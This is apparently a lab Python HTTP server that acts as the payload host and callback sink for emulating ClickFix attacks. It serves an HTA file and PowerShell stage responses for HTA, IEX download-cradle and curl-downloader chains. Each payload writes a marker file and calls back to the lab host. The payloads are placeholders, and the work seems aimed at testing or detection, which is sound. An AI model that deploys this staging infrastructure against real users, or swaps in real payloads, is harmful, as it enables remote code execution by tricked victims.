#!/usr/bin/env python3
# Benign ClickFix lab payload host + callback sink. Lab-internal only (kali 192.168.4.50:8080).
# Serves verify.hta (/verify.hta -> stage2), plus benign stage responses for the additional
# ClickFix FORMS verified in iteration 2: /cradle (Form B), /cmddl (Form C). Logs every request.
import http.server, socketserver, datetime, os, urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
HOST, PORT = "192.168.4.50", 8080
LOG = os.path.join(HERE, "callback.log")

def stage2(id_):   # Form A (remote HTA -> split-var powershell -enc -> this)
    return (
        "$ErrorActionPreference='SilentlyContinue';"
        "Set-Content -Path 'C:\\Users\\Public\\clickfix-marker-2.txt' -Value "
        f"(\"lab clickfix stage2 id={id_} \"+[DateTime]::UtcNow.ToString('o'));"
        "Resolve-DnsName clickfix-stage3.lab -ErrorAction SilentlyContinue | Out-Null;"
        f"try{{Invoke-RestMethod -UseBasicParsing -Uri 'http://192.168.4.50:8080/done?id={id_}' | Out-Null}}catch{{}}"
    )

def cradle():      # Form B (RunMRU powershell IEX download cradle fetches this)
    return (
        "$ErrorActionPreference='SilentlyContinue';"
        "Set-Content -Path 'C:\\Users\\Public\\clickfix-marker-B.txt' -Value "
        "(\"lab clickfix formB download-cradle \"+[DateTime]::UtcNow.ToString('o'));"
        "try{Invoke-RestMethod -UseBasicParsing -Uri 'http://192.168.4.50:8080/doneB' | Out-Null}catch{}"
    )

def cmddl():       # Form C (RunMRU cmd curl-downloader saves + runs this)
    return (
        "$ErrorActionPreference='SilentlyContinue';"
        "Set-Content -Path 'C:\\Users\\Public\\clickfix-marker-C.txt' -Value "
        "(\"lab clickfix formC cmd-downloader \"+[DateTime]::UtcNow.ToString('o'));"
        "try{Invoke-RestMethod -UseBasicParsing -Uri 'http://192.168.4.50:8080/doneC' | Out-Null}catch{}"
    )

class H(http.server.BaseHTTPRequestHandler):
    def _log(self):
        u = urllib.parse.urlparse(self.path)
        with open(LOG, "a") as f:
            f.write(f"{datetime.datetime.utcnow().isoformat()}Z\t{self.client_address[0]}\t"
                    f"{self.command}\t{u.path}\t{u.query}\tUA={self.headers.get('User-Agent','')}\n")
        return urllib.parse.parse_qs(u.query)

    def _send(self, body, ctype="text/plain"):
        b = body.encode() if isinstance(body, str) else body
        self.send_response(200); self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path); q = self._log()
        if u.path == "/verify.hta":
            self._send(open(os.path.join(HERE, "verify.hta"), "rb").read(), "application/hta")
        elif u.path == "/stage2":
            self._send(stage2(q.get("id", ["unknown"])[0]))
        elif u.path == "/cradle":
            self._send(cradle())
        elif u.path == "/cmddl":
            self._send(cmddl())
        elif u.path in ("/done", "/doneB", "/doneC"):
            self._send("ok")
        else:
            self.send_response(404); self.end_headers(); self.wfile.write(b"not found")

    def log_message(self, *a):
        pass

if __name__ == "__main__":
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer((HOST, PORT), H) as httpd:
        with open(LOG, "a") as f:
            f.write(f"{datetime.datetime.utcnow().isoformat()}Z\tSERVER-START\t{HOST}:{PORT}\n")
        httpd.serve_forever()
